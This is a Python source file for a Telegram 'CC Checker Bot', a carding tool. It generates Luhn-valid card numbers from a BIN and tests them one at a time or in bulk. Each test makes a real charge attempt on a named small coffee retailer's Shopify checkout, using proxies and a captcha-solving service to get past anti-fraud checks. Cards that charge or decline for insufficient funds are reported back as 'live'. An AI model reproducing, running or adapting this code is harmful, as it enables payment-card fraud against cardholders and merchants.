import os
import time
import json
import random
import re
import threading
import requests
from queue import Queue, Empty
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, MessageHandler,
    ContextTypes, filters, CallbackQueryHandler
)
from telegram.constants import ParseMode

BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
OWNER_ID = int(os.environ.get("OWNER_ID", "0"))
CAPTCHA_SOLVER_URL = "https://captcha-solver-b78w.onrender.com"

def _keep_alive():
    while True:
        time.sleep(600)
        try:
            requests.get(f"{CAPTCHA_SOLVER_URL}/health", timeout=10)
        except Exception:
            pass

threading.Thread(target=_keep_alive, daemon=True).start()

RETRY_COUNT = 3
RETRY_DELAY = 2

user_sessions = {}
active_checks = {}
active_lock = threading.Lock()


def luhn_checksum(card_number):
    digits = [int(d) for d in card_number]
    odd_digits = digits[-1::-2]
    even_digits = digits[-2::-2]
    total = sum(odd_digits)
    for d in even_digits:
        total += sum(divmod(d * 2, 10))
    return total % 10

def luhn_complete(partial):
    for check in range(10):
        candidate = partial + str(check)
        if luhn_checksum(candidate) == 0:
            return candidate
    return None

def generate_cards(bin_number, count=10):
    bin_number = bin_number.replace(" ", "").replace("|", "")
    total_digits = 16
    cards = []
    attempts = 0
    while len(cards) < count and attempts < count * 20:
        attempts += 1
        needed = total_digits - len(bin_number) - 1
        middle = ''.join([str(random.randint(0, 9)) for _ in range(needed)])
        partial = bin_number + middle
        full = luhn_complete(partial)
        if full:
            month = str(random.randint(1, 12)).zfill(2)
            year = str(random.randint(26, 32))
            cvv = ''.join([str(random.randint(0, 9)) for _ in range(3)])
            cards.append(f"{full}|{month}|{year}|{cvv}")
    return cards

def parse_card(line):
    parts = line.split("|")
    if len(parts) < 4:
        return None
    number = parts[0].strip().replace(" ", "")
    try:
        month = int(parts[1].strip())
        year = int(parts[2].strip())
        if year < 100:
            year = 2000 + year
    except ValueError:
        return None
    cvv = parts[3].strip()
    if not number.isdigit() or month < 1 or month > 12:
        return None
    return number, month, year, cvv

def get_proxies_dict(proxy):
    if not proxy:
        return None
    if proxy.startswith("http"):
        return {"http": proxy, "https": proxy}
    return {"http": f"http://{proxy}", "https": f"http://{proxy}"}

def safe_request(session, method, url, proxies=None, max_retries=RETRY_COUNT, **kwargs):
    kwargs.setdefault("timeout", 25)
    for attempt in range(max_retries):
        try:
            if method == "GET":
                return session.get(url, proxies=proxies, **kwargs)
            else:
                return session.post(url, proxies=proxies, **kwargs)
        except (requests.exceptions.ProxyError,
                requests.exceptions.ConnectionError,
                requests.exceptions.Timeout):
            if attempt < max_retries - 1:
                time.sleep(RETRY_DELAY)
            else:
                raise
        except Exception:
            raise
    return None

def solve_captcha_via_api(service_key, site_key, page_url, service="2captcha"):
    try:
        r = requests.post(
            f"{CAPTCHA_SOLVER_URL}/solve",
            json={"service": service, "service_key": service_key,
                  "site_key": site_key, "page_url": page_url,
                  "type": "recaptchav2", "timeout": 180},
            timeout=200
        )
        data = r.json()
        return data.get("token") if data.get("success") else None
    except Exception:
        return None

def check_card_core(line, proxy=None, captcha_key=None, captcha_service="2captcha"):
    parsed = parse_card(line)
    if not parsed:
        return "error", "Invalid format"

    number, month, year, cvv = parsed
    proxies = get_proxies_dict(proxy)
    session = requests.Session()
    session.max_redirects = 10

    try:
        cookies1 = {
            'localization': 'US', 'cart_currency': 'USD',
            '_shopify_y': '6254e903-a223-4589-a8b6-515c1656d4ca',
            '_shopify_s': '641fe402-bf08-47f5-a36c-38c224c0073d',
            '_shopify_analytics': ':AZzbjEH0AAEA5LsksdvOOJ7-2DpgkFn8mfA7mNkHKh-Wn2UPwt72O_etOCi7oC11Vhf3tu6-SuMs99owozKDDWaMmKwyWLAn4RsU:',
            '_ga': 'GA1.1.671192413.1773209947',
            '_fbp': 'fb.1.1773209947267.743896273211710960',
            '_ga_HXTC4X84PK': 'GS2.1.s1773210011$o1$g1$t1773210385$j39$l0$h0',
            '_shopify_essential': ':AZzbjD6gAAH_W4FAFmSaCfFh5T8uT93_X34JRQTC4wc-kowoUrZulx2erh2DfcBNna0Ji4CyBjs2-V3fDUFtaTftRIuq6i7qqFF1qWjKm_MXE0J_I_caTQA1Bn2aJPA8RPLJKQt-Zbwpni3smrJY9if-m1hgXmhod4fbPy9rIc4TozdtLbfhC5LgoLHHc6cFUcSCy-A_XD24GguoVQrdpYBMiMpl9y3bDw6Pg732hQUDy0plsB0Fz0BIfJSkZ1IdNLolib7MxSIOJ-ZKgije9fYjpV3kyGy1UPSf-lj7V1WEkRewNLhzvP97ffyHcfchhEjRVOgtjYUA7s5OKDRudbWR4bk2tk5R2q8qNnhEw-WNnGcNvfGltFQgIehJeI0KjVtk_NAeLyQDxSogDm_FHVXDkX1144J9nSlDjXcTVbSEE-D2a2XLKjeGKSbFpyJeShvywdqpebwbId93L6zfjh9Y2lxW0Fu-WRUTa9LnOwCpVB2l1Uxl9vdaP7Cw0AwL_BQr_-vVSnOLyYprXYa7VNT-h6mQhySr5nwVz8sNVlP9JYktDaqRQUDjuvzvS_AbCqlx07j3Apc9-0gxYR1e1f273S_Ac8QwSJA5Xt8SbpfeZfzuFbVqDbtYvLwPH7QPa87e9ka8EGWNn6DtgFhxd0Tum3p0wQ5xveMIBtsCpe6s5JO-FZ_iwUxY8LhC-aHpR3DxwAdvTM8eb5w6i4-Bc3rnyD0uI5s9LJp0CiuSfj1iXuuM64t4pka7h2PONCn1sJrdvEjB4cQ4XnoHAHwMCnT0s8kiB7JZ-V8pr5JZ2rSarZHx01P0TxWSPK9KbXwoNXsCNwHLkhgem6vY-kpzaiwCllQob2NN2DFLFTOVB5Ry0Bi2moffWhRDfLJGWX-Dzvpe30AvgWJGhiJdah9BeS6-GDpsTbVXuppj2I9114VBrboah1EDNX5stLPCkLG0OT-6v-O_OpXdhgB4p52IvS4qM1D1_fLGc1hSu0Zun4LbYDvaRgk3hJMwDg0HkMfApj4pM3ofvcbakWK9q-gM97es4c7B0lP2W_xx1iH_Ql7DalDDAV8Yocse4Gi0x60j1qt5MpmlCUkVTNrh4OdTojuYvuMjJL5Wtn42XgNrUOtjS3tN2itW0TZVEPfuEMUmz-srSDcnmPx02-gxHKOZITxQkrs_qg2zZ6zcSN2K0vTTOk57cPiVxkV9aBEvTcnnFII0SHBxtr7rDXpLRPTi-Q1kZk-DA4_szsSvy4OLvp8WVmftmMrg-iXr:',
            '_ga_V2TMG0NW8L': 'GS2.1.s1773209946$o1$g1$t1773210389$j35$l0$h0',
        }
        ua = 'Mozilla/5.0 (Linux; Android 6.0; Nexus 5 Build/MRA58N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Mobile Safari/537.36 Edg/145.0.0.0'

        r1 = safe_request(session, "POST", 'https://happymugcoffee.com/cart/add',
            proxies=proxies, cookies=cookies1,
            headers={'accept': 'application/javascript', 'accept-language': 'en-US,en;q=0.9',
                     'content-type': 'multipart/form-data; boundary=----WebKitFormBoundaryEl22hA5ejXBIbBRX',
                     'origin': 'https://happymugcoffee.com', 'priority': 'u=1, i',
                     'referer': 'https://happymugcoffee.com/products/ancient-forest-china',
                     'sec-ch-ua': '"Not:A-Brand";v="99", "Microsoft Edge";v="145", "Chromium";v="145"',
                     'sec-ch-ua-mobile': '?1', 'sec-ch-ua-platform': '"Android"',
                     'sec-fetch-dest': 'empty', 'sec-fetch-mode': 'cors',
                     'sec-fetch-site': 'same-origin', 'user-agent': ua,
                     'x-requested-with': 'XMLHttpRequest'},
            files={'Size': (None, '1 oz'), 'quantity': (None, '1'),
                   'form_type': (None, 'product'), 'utf8': (None, '\u2713'),
                   'id': (None, '19805509550168'), 'product-id': (None, '1956729290840'),
                   'section-id': (None, 'template--24571569897759__main'),
                   'sections': (None, 'cart-notification-product,cart-notification-button,cart-icon-bubble'),
                   'sections_url': (None, '/products/ancient-forest-china')}
        )
        if r1 is None or r1.status_code not in (200, 201, 422):
            return "error", f"Cart add failed ({r1.status_code if r1 else 'None'})"

        cart_cookie = next((c.value for c in session.cookies if c.name == 'cart'), None)
        cookies2 = dict(cookies1)
        if cart_cookie:
            cookies2['cart'] = cart_cookie
        cookies2['__isp_cart_last_known'] = cart_cookie or ''

        safe_request(session, "GET", 'https://happymugcoffee.com/cart.js',
            proxies=proxies, cookies=cookies2,
            headers={'accept': '*/*', 'accept-language': 'en-US,en;q=0.9',
                     'user-agent': ua, 'referer': 'https://happymugcoffee.com/products/ancient-forest-china',
                     'sec-ch-ua': '"Not:A-Brand";v="99", "Microsoft Edge";v="145", "Chromium";v="145"',
                     'sec-ch-ua-mobile': '?1', 'sec-ch-ua-platform': '"Android"',
                     'sec-fetch-dest': 'empty', 'sec-fetch-mode': 'cors', 'sec-fetch-site': 'same-origin'})

        r_checkout = safe_request(session, "GET", 'https://happymugcoffee.com/checkout',
            proxies=proxies, params={'locale': 'en'}, cookies=cookies2,
            headers={'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                     'accept-language': 'en-US,en;q=0.9', 'user-agent': ua,
                     'referer': 'https://happymugcoffee.com/products/ancient-forest-china',
                     'sec-ch-ua': '"Not:A-Brand";v="99", "Microsoft Edge";v="145", "Chromium";v="145"',
                     'sec-ch-ua-mobile': '?1', 'sec-ch-ua-platform': '"Android"',
                     'sec-fetch-dest': 'document', 'sec-fetch-mode': 'navigate',
                     'sec-fetch-site': 'same-origin', 'sec-fetch-user': '?1',
                     'upgrade-insecure-requests': '1'})

        checkout_token = 'hWN9iKHGKGGtWitUjmPJ25tS'
        if r_checkout and r_checkout.url:
            tok_match = re.search(r'/checkouts/(?:cn/)?([A-Za-z0-9_-]+)', r_checkout.url)
            if tok_match:
                checkout_token = tok_match.group(1)

        captcha_token = None
        if captcha_key:
            captcha_token = solve_captcha_via_api(captcha_key,
                "6LcCR2cUAAAAANS1Gpq_mDIJ2pQuJphsSQJ-xHLl",
                "https://happymugcoffee.com/checkout", captcha_service)

        r_pci = safe_request(session, "POST", 'https://checkout.pci.shopifyinc.com/sessions',
            proxies=proxies,
            headers={'accept': 'application/json', 'accept-language': 'en-US,en;q=0.9',
                     'content-type': 'application/json', 'origin': 'https://checkout.pci.shopifyinc.com',
                     'shopify-identification-signature': 'eyJraWQiOiJ2MSIsImFsZyI6IkhTMjU2In0.eyJjbGllbnRfaWQiOiIyIiwiY2xpZW50X2FjY291bnRfaWQiOiI0NTg1NDg4NDcyIiwidW5pcXVlX2lkIjoiZmUzNWE1MjMzNjc5YjJiZDU4NGE1NzQ5Y2IyZjExYWYiLCJpYXQiOjE3NzMyMTA5Nzh9.AzRqUl3P9Jz83JKNEOjypYSXr4515Ui1nX5lm0uTrug',
                     'user-agent': ua, 'sec-fetch-dest': 'empty', 'sec-fetch-mode': 'cors',
                     'sec-fetch-site': 'same-origin', 'sec-fetch-storage-access': 'active',
                     'sec-ch-ua': '"Not:A-Brand";v="99", "Microsoft Edge";v="145", "Chromium";v="145"',
                     'sec-ch-ua-mobile': '?1', 'sec-ch-ua-platform': '"Android"'},
            json={'credit_card': {'number': number, 'month': month, 'year': year,
                                  'verification_value': cvv, 'start_month': None,
                                  'start_year': None, 'issue_number': '', 'name': 'John Doe'},
                  'payment_session_scope': 'happymugcoffee.com'})

        if r_pci is None:
            return "error", "PCI request failed"
        try:
            pci_data = r_pci.json()
        except Exception:
            return "error", "PCI response not JSON"

        payment_token = pci_data.get('id', '')
        if not payment_token:
            return "error", f"No payment token: {pci_data}"

        session_token = 'AAEBEU5uBzsMnB-yIS32NJTSzxk03pPgNfAo8t9d6EqryYqQsqwcshDZS4qmquOqLzGhBqM7QwQcaeuHTH4f1uHwdWTRMq4K1_vOJKJBOhWCvz7EdnVcSn-pTZa5-Dynsez7EDgOBvP7dsIkWWmwz8JrdFmQvGDWAtnATQmbhFU-Dbir-wrJUIh_FHQ5XB7g0Thw024YU35tbCBHa38oqEsIJakOkvg46qVZ'
        build_id = 'c4be5af6fe08c86cbcd25567fb30d5eb414c9c25'
        gql_headers = {
            'accept': 'application/json', 'accept-language': 'en',
            'content-type': 'application/json',
            'referer': f'https://happymugcoffee.com/checkouts/cn/{checkout_token}/en/',
            'shopify-checkout-client': 'checkout-web/1.0',
            'shopify-checkout-source': f'id="{checkout_token}", type="cn"',
            'user-agent': ua,
            'x-checkout-one-session-token': session_token,
            'x-checkout-web-build-id': build_id,
            'x-checkout-web-deploy-stage': 'production',
            'x-checkout-web-server-handling': 'fast',
            'x-checkout-web-server-rendering': 'yes',
            'x-checkout-web-source-id': checkout_token,
            'sec-ch-ua': '"Not:A-Brand";v="99", "Microsoft Edge";v="145", "Chromium";v="145"',
            'sec-ch-ua-mobile': '?1', 'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty', 'sec-fetch-mode': 'cors', 'sec-fetch-site': 'same-origin',
        }
        submit_body = {
            "query": "mutation SubmitForCompletion($input: SubmitForCompletionInput!, $attemptToken: String!) { submitForCompletion(input: $input, attemptToken: $attemptToken) { __typename ... on SubmitSuccess { receipt { __typename id } } ... on SubmitAlreadyAccepted { receipt { __typename id } } ... on SubmitFailed { reason } ... on SubmitThrottled { pollAfter } } }",
            "variables": {
                "input": {"payment": {"paymentLines": [{"amount": {"amount": "8.0", "currencyCode": "USD"},
                    "dueAt": None, "paymentMethod": {"billingAddress": {"address1": "123 Test St",
                    "city": "New York", "countryCode": "US", "firstName": "John", "lastName": "Doe",
                    "postalCode": "10001", "zoneCode": "NY"}, "paymentToken": payment_token,
                    "type": "CREDIT_CARD"}}], "totalAmount": {"amount": "8.0", "currencyCode": "USD"}}},
                "attemptToken": session_token},
            "operationName": "SubmitForCompletion"
        }
        if captcha_token:
            submit_body["variables"]["input"]["recaptchaToken"] = captcha_token

        r_submit = safe_request(session, "POST",
            'https://happymugcoffee.com/checkouts/internal/graphql',
            proxies=proxies, headers=gql_headers, json=submit_body, cookies=cookies2)
        if r_submit is None:
            return "error", "Submit request failed"

        try:
            submit_data = r_submit.json()
        except Exception:
            return "error", "Submit response not JSON"

        submit_result = submit_data.get('data', {}).get('submitForCompletion', {})
        typename = submit_result.get('__typename', '')
        receipt_id = None
        if typename in ('SubmitSuccess', 'SubmitAlreadyAccepted'):
            receipt_id = submit_result.get('receipt', {}).get('id', '')

        if receipt_id:
            params_poll = {
                'operationName': 'PollForReceipt',
                'variables': json.dumps({"receiptId": receipt_id, "sessionToken": session_token}),
                'id': 'baa45c97a49dae99440b5f8a954dfb31b01b7af373f5335204c29849f3397502',
            }
            for _ in range(10):
                time.sleep(2)
                r_poll = safe_request(session, "GET",
                    'https://happymugcoffee.com/checkouts/internal/graphql/persisted',
                    proxies=proxies, params=params_poll, headers=gql_headers, cookies=cookies2)
                if r_poll is None:
                    continue
                try:
                    poll_data = r_poll.json()
                except Exception:
                    continue
                receipt = poll_data.get('data', {}).get('receipt', {})
                if not receipt:
                    continue
                status = receipt.get('__typename', '')
                if status == 'ProcessedReceipt':
                    payments = receipt.get('payments', [])
                    pr = payments[0].get('transaction', {}).get('status', '') if payments else ''
                    if pr.upper() == 'SUCCESS' or receipt.get('orderConfirmation'):
                        return "live", "Charged"
                    return "dead", pr
                elif status == 'FailedReceipt':
                    return "dead", receipt.get('processingError', {}).get('message', 'FailedReceipt')
            return "dead", "Poll timeout"
        else:
            if typename == 'SubmitFailed':
                reason = submit_result.get('reason', '')
                live_kw = ['insufficient', 'funds', 'do_not_honor', 'generic_decline', 'card_velocity_exceeded']
                if any(k in reason.lower() for k in live_kw):
                    return "live", reason
                return "dead", reason
            elif typename == 'SubmitThrottled':
                return "error", f"Throttled ({submit_result.get('pollAfter', '?')}s)"
            return "dead", typename or "Unknown"

    except requests.exceptions.ProxyError as e:
        return "error", f"Proxy error: {e}"
    except requests.exceptions.ConnectionError as e:
        return "error", f"Connection error: {e}"
    except requests.exceptions.Timeout:
        return "error", "Timeout"
    except Exception as e:
        return "error", f"{type(e).__name__}: {e}"


def get_user_session(uid):
    if uid not in user_sessions:
        user_sessions[uid] = {
            "proxy": None,
            "captcha_key": None,
            "captcha_service": "2captcha",
            "threads": 1,
        }
    return user_sessions[uid]


async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    text = (
        "🤖 *CC Checker Bot*\n\n"
        "*Commands:*\n"
        "`/chk 4111111111111111|12|28|123` - Single card check\n"
        "`/mchk` - Mass check (reply to .txt file)\n"
        "`/gen 484810 10` - Generate cards from BIN\n"
        "`/setproxy ip:port` - Set proxy\n"
        "`/delproxy` - Remove proxy\n"
        "`/setcaptcha KEY service` - Set captcha key\n"
        "`/setthreads 5` - Set thread count\n"
        "`/stop` - Stop active mass check\n"
        "`/info` - Your current settings\n"
        "`/help` - Show this menu"
    )
    await update.message.reply_text(text, parse_mode=ParseMode.MARKDOWN)

async def cmd_help(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await cmd_start(update, ctx)

async def cmd_info(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    s = get_user_session(uid)
    text = (
        f"⚙️ *Your Settings*\n\n"
        f"Proxy: `{s['proxy'] or 'None (proxyless)'}`\n"
        f"Captcha Key: `{'Set ✅' if s['captcha_key'] else 'Not set ❌'}`\n"
        f"Captcha Service: `{s['captcha_service']}`\n"
        f"Threads: `{s['threads']}`"
    )
    await update.message.reply_text(text, parse_mode=ParseMode.MARKDOWN)

async def cmd_setproxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not ctx.args:
        await update.message.reply_text("Usage: `/setproxy ip:port` or `/setproxy user:pass@ip:port`", parse_mode=ParseMode.MARKDOWN)
        return
    proxy = ctx.args[0].strip()
    get_user_session(uid)["proxy"] = proxy
    await update.message.reply_text(f"✅ Proxy set: `{proxy}`", parse_mode=ParseMode.MARKDOWN)

async def cmd_delproxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    get_user_session(uid)["proxy"] = None
    await update.message.reply_text("✅ Proxy removed. Running proxyless.")

async def cmd_setcaptcha(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not ctx.args:
        await update.message.reply_text(
            "Usage: `/setcaptcha YOUR_KEY service`\nServices: `2captcha` `capsolver` `anticaptcha` `capmonster`",
            parse_mode=ParseMode.MARKDOWN)
        return
    key = ctx.args[0].strip()
    svc = ctx.args[1].strip().lower() if len(ctx.args) > 1 else "2captcha"
    if svc not in ("2captcha", "capsolver", "anticaptcha", "capmonster"):
        svc = "2captcha"
    s = get_user_session(uid)
    s["captcha_key"] = key
    s["captcha_service"] = svc
    await update.message.reply_text(f"✅ Captcha set\nService: `{svc}`\nKey: `{key[:6]}...`", parse_mode=ParseMode.MARKDOWN)

async def cmd_setthreads(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not ctx.args or not ctx.args[0].isdigit():
        await update.message.reply_text("Usage: `/setthreads 5`", parse_mode=ParseMode.MARKDOWN)
        return
    n = max(1, min(int(ctx.args[0]), 10))
    get_user_session(uid)["threads"] = n
    await update.message.reply_text(f"✅ Threads set to `{n}`", parse_mode=ParseMode.MARKDOWN)

async def cmd_chk(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not ctx.args:
        await update.message.reply_text("Usage: `/chk 4111111111111111|12|28|123`", parse_mode=ParseMode.MARKDOWN)
        return
    line = ctx.args[0].strip()
    s = get_user_session(uid)
    msg = await update.message.reply_text(f"⏳ Checking: `{line}`...", parse_mode=ParseMode.MARKDOWN)
    start = time.time()

    def do_check():
        return check_card_core(line, s["proxy"], s["captcha_key"], s["captcha_service"])

    import concurrent.futures
    loop = ctx.application.loop if hasattr(ctx.application, 'loop') else None

    result, reason = await ctx.application.loop.run_in_executor(None, do_check)
    elapsed = round(time.time() - start, 2)

    parsed = parse_card(line)
    bin_num = line[:6] if line else "?"

    if result == "live":
        icon = "✅"
        label = "LIVE"
    elif result == "dead":
        icon = "❌"
        label = "DEAD"
    else:
        icon = "⚠️"
        label = "ERROR"

    text = (
        f"{icon} *{label}*\n\n"
        f"Card: `{line}`\n"
        f"BIN: `{bin_num}`\n"
        f"Response: `{reason}`\n"
        f"Time: `{elapsed}s`"
    )
    await msg.edit_text(text, parse_mode=ParseMode.MARKDOWN)

async def cmd_gen(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        await update.message.reply_text("Usage: `/gen 484810 10`", parse_mode=ParseMode.MARKDOWN)
        return
    bin_num = ctx.args[0].strip()
    count = int(ctx.args[1]) if len(ctx.args) > 1 and ctx.args[1].isdigit() else 10
    count = max(1, min(count, 50))

    if not bin_num.isdigit() or len(bin_num) < 4:
        await update.message.reply_text("❌ Invalid BIN. Use at least 4 digits.", parse_mode=ParseMode.MARKDOWN)
        return

    cards = generate_cards(bin_num, count)
    if not cards:
        await update.message.reply_text("❌ Could not generate cards for this BIN.")
        return

    cards_text = "\n".join(cards)
    header = f"🎲 *Generated {len(cards)} cards from BIN `{bin_num}`*\n\n"

    if len(cards) <= 20:
        await update.message.reply_text(header + f"`{cards_text}`", parse_mode=ParseMode.MARKDOWN)
    else:
        file_content = cards_text.encode("utf-8")
        from io import BytesIO
        bio = BytesIO(file_content)
        bio.name = f"gen_{bin_num}.txt"
        await update.message.reply_document(document=bio, caption=f"Generated {len(cards)} cards from BIN `{bin_num}`", parse_mode=ParseMode.MARKDOWN)

async def cmd_stop(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    with active_lock:
        if uid in active_checks:
            active_checks[uid]["stop"] = True
            await update.message.reply_text("🛑 Stop signal sent. Finishing current card...")
        else:
            await update.message.reply_text("No active mass check running.")

async def cmd_mchk(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    with active_lock:
        if uid in active_checks:
            await update.message.reply_text("⚠️ You already have an active check. Use /stop first.")
            return

    msg = update.message
    file_obj = None

    if msg.reply_to_message and msg.reply_to_message.document:
        file_obj = msg.reply_to_message.document
    elif msg.document:
        file_obj = msg.document

    if not file_obj:
        await msg.reply_text("📎 Reply to a .txt file with cards (one per line: `NUM|MM|YY|CVV`) and use /mchk", parse_mode=ParseMode.MARKDOWN)
        return

    tg_file = await ctx.bot.get_file(file_obj.file_id)
    from io import BytesIO
    bio = BytesIO()
    await tg_file.download_to_memory(bio)
    bio.seek(0)
    lines = [l.strip() for l in bio.read().decode("utf-8", errors="ignore").splitlines() if l.strip()]

    if not lines:
        await msg.reply_text("❌ File is empty.")
        return

    s = get_user_session(uid)
    status_msg = await msg.reply_text(
        f"🚀 Starting mass check...\nCards: `{len(lines)}`\nThreads: `{s['threads']}`\nProxy: `{'Yes' if s['proxy'] else 'No'}`",
        parse_mode=ParseMode.MARKDOWN
    )

    with active_lock:
        active_checks[uid] = {"stop": False}

    def run_mass_check():
        q = Queue()
        for l in lines:
            q.put(l)

        counters = {"live": 0, "dead": 0, "error": 0, "total": 0}
        live_cards = []
        lock = threading.Lock()
        proxy_idx = [0]
        proxy_lock = threading.Lock()

        def worker():
            while True:
                with active_lock:
                    if active_checks.get(uid, {}).get("stop"):
                        break
                try:
                    line = q.get(timeout=2)
                except Empty:
                    break
                proxy = None
                if s["proxy"]:
                    proxy = s["proxy"]
                result, reason = check_card_core(line, proxy, s["captcha_key"], s["captcha_service"])
                with lock:
                    counters["total"] += 1
                    if result == "live":
                        counters["live"] += 1
                        live_cards.append(f"{line} | {reason}")
                    elif result == "dead":
                        counters["dead"] += 1
                    else:
                        counters["error"] += 1
                q.task_done()

        threads = [threading.Thread(target=worker, daemon=True) for _ in range(s["threads"])]
        for t in threads:
            t.start()

        last_update = time.time()
        while any(t.is_alive() for t in threads):
            time.sleep(3)
            if time.time() - last_update >= 10:
                last_update = time.time()
                import asyncio
                try:
                    asyncio.run_coroutine_threadsafe(
                        status_msg.edit_text(
                            f"⏳ *Checking...*\n\n"
                            f"✅ Live: `{counters['live']}`\n"
                            f"❌ Dead: `{counters['dead']}`\n"
                            f"⚠️ Error: `{counters['error']}`\n"
                            f"📊 Total: `{counters['total']}/{len(lines)}`",
                            parse_mode=ParseMode.MARKDOWN
                        ),
                        ctx.application.loop
                    )
                except Exception:
                    pass

        for t in threads:
            t.join()

        with active_lock:
            active_checks.pop(uid, None)

        import asyncio

        async def send_result():
            result_text = (
                f"✅ *Mass Check Complete!*\n\n"
                f"✅ Live: `{counters['live']}`\n"
                f"❌ Dead: `{counters['dead']}`\n"
                f"⚠️ Error: `{counters['error']}`\n"
                f"📊 Total: `{counters['total']}`"
            )
            await status_msg.edit_text(result_text, parse_mode=ParseMode.MARKDOWN)

            if live_cards:
                live_text = "\n".join(live_cards)
                from io import BytesIO
                bio = BytesIO(live_text.encode("utf-8"))
                bio.name = "live.txt"
                await ctx.bot.send_document(
                    chat_id=uid,
                    document=bio,
                    caption=f"🟢 *{len(live_cards)} Live Cards Found!*",
                    parse_mode=ParseMode.MARKDOWN
                )

        asyncio.run_coroutine_threadsafe(send_result(), ctx.application.loop)

    threading.Thread(target=run_mass_check, daemon=True).start()


async def main():
    if not BOT_TOKEN:
        print("[ERROR] BOT_TOKEN env variable not set!")
        return

    import asyncio as _asyncio

    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("info", cmd_info))
    app.add_handler(CommandHandler("chk", cmd_chk))
    app.add_handler(CommandHandler("mchk", cmd_mchk))
    app.add_handler(CommandHandler("gen", cmd_gen))
    app.add_handler(CommandHandler("setproxy", cmd_setproxy))
    app.add_handler(CommandHandler("delproxy", cmd_delproxy))
    app.add_handler(CommandHandler("setcaptcha", cmd_setcaptcha))
    app.add_handler(CommandHandler("setthreads", cmd_setthreads))
    app.add_handler(CommandHandler("stop", cmd_stop))

    print("[+] Bot started...")
    await app.initialize()
    await app.start()
    await app.updater.start_polling(drop_pending_updates=True)
    print("[+] Polling active. Running forever...")
    await _asyncio.Event().wait()

import asyncio as _asyncio_main

if __name__ == "__main__":
    while True:
        try:
            _asyncio_main.run(main())
        except Exception as e:
            print(f"[CRASH] Bot crashed: {e} - Restarting in 5s...")
            time.sleep(5)
